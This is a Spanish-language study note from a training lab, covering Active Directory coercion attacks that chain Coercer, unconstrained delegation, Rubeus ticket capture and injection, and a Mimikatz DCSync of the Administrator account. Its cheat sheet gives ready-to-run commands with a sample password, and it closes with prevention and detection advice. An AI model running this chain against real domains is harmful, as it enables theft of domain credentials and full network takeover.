---
tags:
  - activedirectory
  - coercion
  - delegation
  - rubeus
---
## Conceptos Clave (TL;DR)

- **Coercing**: forzar a `RemoteServer$` (ej. un DC) a autenticarse contra una máquina del atacante. Varias funciones RPC lo permiten (no solo el PrinterBug); **Coercer** explota todas a la vez (MS-EFSR, MS-DFSNM, MS-RPRN).
- Follow-up usado aquí: forzar al DC a conectar a un servidor con **Unconstrained Delegation** (UD) ya comprometido, cachear su **TGT** y exportarlo. Con el TGT del DC se hace DCSync.

## Herramientas Clave

| Herramienta | Uso |
|---|---|
| PowerView | `Get-NetComputer -Unconstrained` |
| Rubeus | `monitor`, `ptt` |
| Coercer | Coerción multi-RPC |
| Mimikatz | DCSync con el TGT robado |

## Cheat Sheet de Comandos

```powershell
# 1. Identificar equipos con Unconstrained Delegation (los DCs lo tienen por defecto)
Get-NetComputer -Unconstrained | select samaccountname

# 2. En el servidor UD comprometido (ej. WS001): monitorear TGTs nuevos
.\Rubeus.exe monitor /interval:1
```
```bash
# 3. Desde Kali: coercionar a DC1 para que conecte a WS001
Coercer -u bob -p Slavi123 -d eagle.local -l ws001.eagle.local -t dc1.eagle.local
```
```powershell
# 4. Rubeus captura el TGT de DC1$; inyectarlo
.\Rubeus.exe ptt /ticket:doIFdDCCBXCg...
klist
# 5. DCSync como el DC
.\mimikatz.exe "lsadump::dcsync /domain:eagle.local /user:Administrator"
```

## Prevención

- No hay solución out-of-the-box (Windows no da control granular de RPC). Opciones:
  1. **RPC Firewall** (zeronetworks) para bloquear las funciones peligrosas (por OPNUM).
  2. Bloquear la salida de DCs y servidores core a los puertos **139** y **445**, salvo entre DCs (replicación). Esto también cubre funciones RPC nuevas.

## Detección (logs)

- Sin software extra, los logs del host firewall son la mejor opción: muchas conexiones entrantes al DC seguidas de salientes al atacante (puerto 445), repetidas por cada función de Coercer.
- Cualquier tráfico saliente bloqueado a **139**/**445** es sospechoso.
